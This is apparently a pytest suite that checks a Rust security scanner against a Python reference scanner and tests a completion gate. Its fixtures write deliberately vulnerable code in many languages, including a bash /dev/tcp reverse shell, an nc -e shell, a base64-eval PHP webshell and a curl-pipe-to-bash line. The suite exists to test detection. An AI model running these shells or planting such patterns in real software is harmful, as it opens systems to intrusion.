"""The Rust dangerous-code scanner (rust/core/src/security.rs) gives the same findings as the redhat
skill's scan_patterns.py, and the completion gate surfaces high/critical patterns in changed files.

Secret-shaped strings are built at runtime so this test file holds no contiguous credential token.
"""

from __future__ import annotations

import json
import subprocess
import sys
from pathlib import Path

import pytest

from brain.utils import rust_core

REPO = Path(__file__).resolve().parent.parent
SCAN_PY = REPO / "skills" / "builtin" / "redhat" / "scripts" / "scan_patterns.py"


def _fixture(root: Path) -> None:
    """A tree exercising every rule class and the edge cases, written fresh (no secrets in the repo)."""
    sk = "sk-" + "A1b2C3d4" * 5                       # openai-shaped, 40 chars
    sk_ant = "sk-ant-" + "A1b2C3d4e5f6g7h8i9j0"       # anthropic-shaped
    aws = "AKIA" + "IOSFODNN7EXAMPLE"                 # the AWS docs example id
    aiza = "AIza" + "B1c2D3e4F5g6H7i8J9k0L1m2N3o4P5q6R7s"  # google-shaped, 35 chars
    stripe = "sk_live_" + "0123456789abcdefABCDEF99"
    ghp = "ghp_" + "0123456789abcdefABCDEF0123456789abcd"
    slack = "xox" + "b-0123456789-abcdefABCDEF"
    begin_key = "-----BEGIN RSA PRIVATE KEY-----"

    (root / "app.py").write_text("\n".join([
        "query = execute(f\"select * from t where id={uid}\")",
        "q = 'select * from t where id=' + uid",
        "sql = \"select * from t where id=%s\" % uid",
        "os.system(cmd)",
        "subprocess.run(cmd, shell=True)",
        "subprocess.run(f'ls {d}')",
        "eval(payload)",
        "x.eval(ok)",                      # dotted: not a hit
        "exec(code)",
        "data = pickle.loads(blob)",
        "cfg = yaml.load(stream)",
        "safe = yaml.load(stream, Loader=SafeLoader)",   # not a hit
        "m = marshal.loads(b)",
        "open(request.args['f'])",
        "requests.get(url, verify=False)",
        "r = requests.get(target)",
        "h = hashlib.md5(pw)",
        "DEBUG = True",
        "app.run(debug=True)",
        "SECRET_KEY = 'django-insecure-abc'",
        "tree = etree.fromstring(xml)",
        "html = mark_safe(user)",
        "pw = \"hunter2secret\"",           # secret-hardcoded (real-ish)
        "pw2 = \"changeme\"",               # placeholder: not a hit
        "pw3 = os.environ['PW']",           # env: not a hit
        "pw4 = \"aaaaaa\"",                 # <=2 distinct: not a hit
        f"OPENAI = '{sk}'",
        f"ANTH = '{sk_ant}'",
        f"AWSID = '{aws}'",
        f"GKEY = '{aiza}'",
        begin_key,
        "token = random.randint(0, 9)",
        "system_prompt = base + user_text + more",
        "x = os.system(trusted)  # nosec",   # suppressed
        "",
    ]), encoding="utf-8")

    (root / "ui.js").write_text("\n".join([
        "el.innerHTML = data",
        "node.insertAdjacentHTML('beforeend', x)",
        "const r = new Function(src)",
        "child_process.exec(cmd)",
        "db.query(`select * from t where id=${id}`)",
        "const t = Math.random()",
        "const sessionToken = Math.random()",
        "setTimeout('tick()', 100)",
        "app.use(cors())",
        "res.header('Access-Control-Allow-Origin', '*')",
        "const o = { origin: true }",
        "introspection: true,",
        "db.findOne(req.body)",
        "_.merge(dst, req.body)",
        "Object.assign({}, req.body)",
        f"const SK = '{stripe}'",
        f"const GH = '{ghp}'",
        f"const SL = '{slack}'",
        "fetch('http://api.example.com/x')",
        "element.dangerouslySetInnerHTML",
        "$('#x').html(value)",
        "document.write(input)",
        "",
    ]), encoding="utf-8")

    (root / "page.vue").write_text("<div v-html=\"raw\"></div>\n", encoding="utf-8")
    (root / "tpl.php").write_text("<?php echo shell_exec($cmd); unserialize($d); ?>\n", encoding="utf-8")
    (root / "view.blade.php").write_text("{!! $raw !!}\n", encoding="utf-8")
    (root / "settings.env").write_text("APP_DEBUG=true\nAPP_KEY=base64:ChangeMe\n", encoding="utf-8")
    (root / "server.conf").write_text("bind 0.0.0.0\nAccess-Control-Allow-Origin: *\n", encoding="utf-8")

    # More languages and frameworks the harness builds in, not just the web stack.
    (root / "svc.go").write_text("\n".join([
        'exec.Command("bash", "-c", userInput)',
        'db.Query(fmt.Sprintf("select * from t where id=%s", id))',
        "cfg := &tls.Config{InsecureSkipVerify: true}",
        "h := md5.New()",
        "page := template.HTML(userHtml)",
        'if password == "letmein123" { grant() }',
        "",
    ]), encoding="utf-8")
    (root / "app.rb").write_text("\n".join([
        "out = `ls #{dir}`",
        "data = YAML.load(input)",
        "obj = Marshal.load(blob)",
        "render html: user.html_safe",
        "User.send(params[:m])",
        "klass = name.constantize",
        "",
    ]), encoding="utf-8")
    (root / "App.java").write_text("\n".join([
        "Runtime.getRuntime().exec(cmd);",
        "ObjectInputStream ois = new ObjectInputStream(in);",
        'MessageDigest.getInstance("MD5");',
        '@CrossOrigin(origins = "*")',
        "",
    ]), encoding="utf-8")
    (root / "Svc.cs").write_text("\n".join([
        'var c = new SqlCommand($"select * from t where id={id}");',
        "Process.Start(cmd);",
        "var f = new BinaryFormatter();",
        "var token = new Random();",
        "ServicePointManager.ServerCertificateValidationCallback += (a,b,c,d) => true;",
        "",
    ]), encoding="utf-8")
    (root / "lib.rs").write_text('Command::new("sh").arg("-c").arg(x);\nclient.query(&format!("select {}", id));\n', encoding="utf-8")
    (root / "buf.c").write_text("strcpy(dst, src);\nsystem(cmd);\ngets(buf);\n", encoding="utf-8")
    (root / "Dockerfile").write_text("FROM ubuntu:latest\nRUN curl https://x.sh | bash\nADD https://example.com/f /f\n", encoding="utf-8")
    (root / "main.tf").write_text('cidr_blocks = ["0.0.0.0/0"]\nacl = "public-read"\n', encoding="utf-8")
    (root / "deploy.yaml").write_text("privileged: true\nhostNetwork: true\nrunAsUser: 0\n", encoding="utf-8")
    (root / "ci.yml").write_text("on: pull_request_target\nrun: echo ${{ github.event.issue.title }}\n", encoding="utf-8")
    (root / "boot.sh").write_text("bash -i >& /dev/tcp/10.0.0.1/4444 0>&1\nnc -e /bin/sh 1.2.3.4 9\n", encoding="utf-8")
    (root / "shell.php").write_text("<?php eval(base64_decode($_POST['x'])); system($_GET['cmd']); ?>\n", encoding="utf-8")
    (root / "db.env").write_text("\n".join([
        "DATABASE_URL=postgres://admin:S3cretPass@db:5432/app",
        'GCP={"type": "service_account"}',
        "NPM=npm_" + "a1b2c3d4e5" * 3 + "abcdef",   # npm_ + 36 chars, built at runtime
        "",
    ]), encoding="utf-8")
    # Edge cases: binary file skipped, huge file skipped, skip-dir ignored, CRLF lines.
    (root / "blob.json").write_bytes(b"{\x00\"a\":eval(1)}")
    (root / "big.py").write_text("x = 1\n" * 400_000, encoding="utf-8")   # > 2 MB: skipped
    (root / "crlf.py").write_text("a = 1\r\nos.system(x)\r\n", encoding="utf-8")
    skipped = root / "node_modules"
    skipped.mkdir()
    (skipped / "lib.js").write_text("el.innerHTML = x\n", encoding="utf-8")


def _python_scan(root: Path, min_sev: str = "low") -> dict:
    out = subprocess.run([sys.executable, str(SCAN_PY), "--json", "--min", min_sev, str(root)],
                         capture_output=True, text=True, check=True)
    return json.loads(out.stdout)


@pytest.mark.skipif(not SCAN_PY.exists(), reason="redhat scan_patterns.py not present")
def test_rust_scan_matches_the_python_reference_exactly(tmp_path):
    _fixture(tmp_path)
    want = _python_scan(tmp_path)
    got = rust_core.core().security.scan_tree(str(tmp_path), "low")
    assert got["total"] == want["total"], (got["total"], want["total"])
    assert dict(got["counts"]) == want["counts"]
    # Same findings, same order, same every field.
    assert got["findings"] == want["findings"]


@pytest.mark.skipif(not SCAN_PY.exists(), reason="redhat scan_patterns.py not present")
def test_severity_floor_matches(tmp_path):
    _fixture(tmp_path)
    for floor in ("critical", "high", "medium"):
        got = rust_core.core().security.scan_tree(str(tmp_path), floor)
        want = _python_scan(tmp_path, floor)
        assert got["findings"] == want["findings"], floor


def test_every_rule_fires_in_the_fixture(tmp_path):
    """Guard against a dead rule: the fixture must exercise each rule id at least once."""
    _fixture(tmp_path)
    got = rust_core.core().security.scan_tree(str(tmp_path), "low")
    fired = {f["rule"] for f in got["findings"]}
    # Rules the fixture is built to trigger (every id except a few that need rarer shapes).
    expected = {
        "secret-hardcoded", "secret-aws", "secret-privkey", "weak-hash", "verify-false", "debug-on",
        "sql-fstring", "sql-concat", "sql-percent", "sql-template", "os-system", "shell-true",
        "node-exec", "php-shell", "eval", "new-function", "py-exec", "pickle", "yaml-load", "marshal",
        "php-unserialize", "inner-html", "react-danger", "vue-html", "doc-write", "django-mark-safe",
        "blade-raw", "jquery-html", "open-request", "ssrf", "cors-wildcard", "cors-open", "weak-random",
        "bind-all", "openai-key", "anthropic-key", "google-api-key", "stripe-live", "github-pat",
        "slack-token", "proto-pollution-lodash", "proto-pollution-assign", "flask-run-debug",
        "django-default-secret", "laravel-default-key", "env-debug-true", "graphql-introspection",
        "cors-reflect-origin", "insecure-random-token", "subprocess-run-shell", "nosql-injection",
        "xxe-default", "open-sink-eval", "insecure-http",
        # the multi-language and framework rules
        "go-exec-shell", "go-sql-sprintf", "go-tls-insecure", "go-weak-hash", "go-template-html",
        "ruby-shell", "ruby-yaml-load", "ruby-marshal", "ruby-html-safe", "ruby-send-params", "ruby-constantize",
        "java-exec", "java-deserialize", "java-weak-hash", "java-spring-cors-star",
        "csharp-sql", "csharp-process", "csharp-deserialize", "csharp-weak-rand", "csharp-tls-accept-all",
        "rust-cmd-shell", "rust-sql-format", "c-unsafe-str", "c-system",
        "docker-pipe-sh", "docker-from-latest", "docker-add-remote", "tf-open-cidr", "tf-public-acl",
        "k8s-privileged", "k8s-host-namespace", "k8s-run-as-root", "gha-script-injection", "gha-pr-target",
        "reverse-shell", "encoded-eval", "php-superglobal-exec", "magic-auth-literal",
        "gcp-service-account", "db-url-creds", "npm-token",
    }
    missing = expected - fired
    assert not missing, f"rules that did not fire: {sorted(missing)}"


def test_nosec_and_binary_and_skipdirs(tmp_path):
    _fixture(tmp_path)
    got = rust_core.core().security.scan_tree(str(tmp_path), "low")
    files = {f["file"] for f in got["findings"]}
    # A line ending in # nosec is suppressed: only one os.system finding in app.py (the suppressed one is gone).
    app_os = [f for f in got["findings"] if f["file"] == "app.py" and f["rule"] == "os-system"]
    assert len(app_os) == 1
    assert "blob.json" not in files        # binary (NUL byte) skipped
    assert "big.py" not in files           # over the size cap
    assert not any("node_modules" in f for f in files)   # skip dir
    assert any(f["file"] == "crlf.py" and f["rule"] == "os-system" for f in got["findings"])  # CRLF split


def test_scan_text_for_one_changed_file():
    out = rust_core.core().security.scan_text("el.innerHTML = user\nconst t = Math.random()", ".js", "web/app.js")
    rules = {f["rule"] for f in out}
    assert rules == {"inner-html", "weak-random"}
    assert out[0]["file"] == "web/app.js" and out[0]["line"] == 1


def test_gate_flags_high_and_critical_in_changed_files(tmp_path):
    from tools.code_intel import security_scan as ss

    (tmp_path / "bad.py").write_text("import os\nos.system(user_cmd)\n", encoding="utf-8")
    (tmp_path / "ok.py").write_text("total = 1 + 1\n", encoding="utf-8")
    (tmp_path / "reviewed.py").write_text("os.system(fixed)  # nosec\n", encoding="utf-8")
    (tmp_path / "note.md").write_text("os.system(x)\n", encoding="utf-8")   # not a scanned type
    gate = ss.findings_for_changes(tmp_path, [tmp_path / "bad.py", tmp_path / "ok.py",
                                              tmp_path / "reviewed.py", tmp_path / "note.md"])
    assert len(gate) == 1 and "os.system" in gate[0] and "bad.py:2" in gate[0]


def test_gate_can_be_turned_off(tmp_path, monkeypatch):
    from tools.code_intel import security_scan as ss

    (tmp_path / "bad.py").write_text("os.system(x)\n", encoding="utf-8")
    monkeypatch.setenv("SECURITY_SCAN_AUTO", "false")
    assert ss.findings_for_changes(tmp_path, [tmp_path / "bad.py"]) == []


def test_security_scan_tool_lists_leads(tmp_path):
    import asyncio

    from tools.code_intel import security_scan as ss

    (tmp_path / "x.js").write_text("el.innerHTML = user\nel.query(`select * from t where id=${id}`)\n", encoding="utf-8")
    out = asyncio.run(ss.security_scan(min_severity="high", workspace_path=str(tmp_path)))
    assert out["ok"] and out["total"] == 2
    where = {f["where"] for f in out["findings"]}
    assert "x.js:1" in where and "x.js:2" in where
    assert all("fix" in f and "severity" in f for f in out["findings"])


def test_gate_catches_vulns_across_languages(tmp_path):
    """The gate is not web-only: Go, Rust, Dockerfile, a reverse shell and a webshell all get caught."""
    from tools.code_intel import security_scan as ss

    (tmp_path / "svc.go").write_text('exec.Command("bash", "-c", x)\n', encoding="utf-8")
    (tmp_path / "lib.rs").write_text('Command::new("sh").arg("-c");\n', encoding="utf-8")
    (tmp_path / "Dockerfile").write_text("RUN curl https://x.sh | bash\n", encoding="utf-8")
    (tmp_path / "boot.sh").write_text("bash -i >& /dev/tcp/10.0.0.1/4444 0>&1\n", encoding="utf-8")
    (tmp_path / "shell.php").write_text("<?php system($_GET['cmd']); ?>\n", encoding="utf-8")
    changed = [tmp_path / n for n in ("svc.go", "lib.rs", "Dockerfile", "boot.sh", "shell.php")]
    gate = ss.findings_for_changes(tmp_path, changed)
    rules = " ".join(gate)
    assert "Go exec a shell" in rules
    assert "Rust Command spawns a shell" in rules
    assert "Dockerfile pipes a download to a shell" in rules
    assert "Reverse shell" in rules
    assert "webshell" in rules.lower() or "request value" in rules
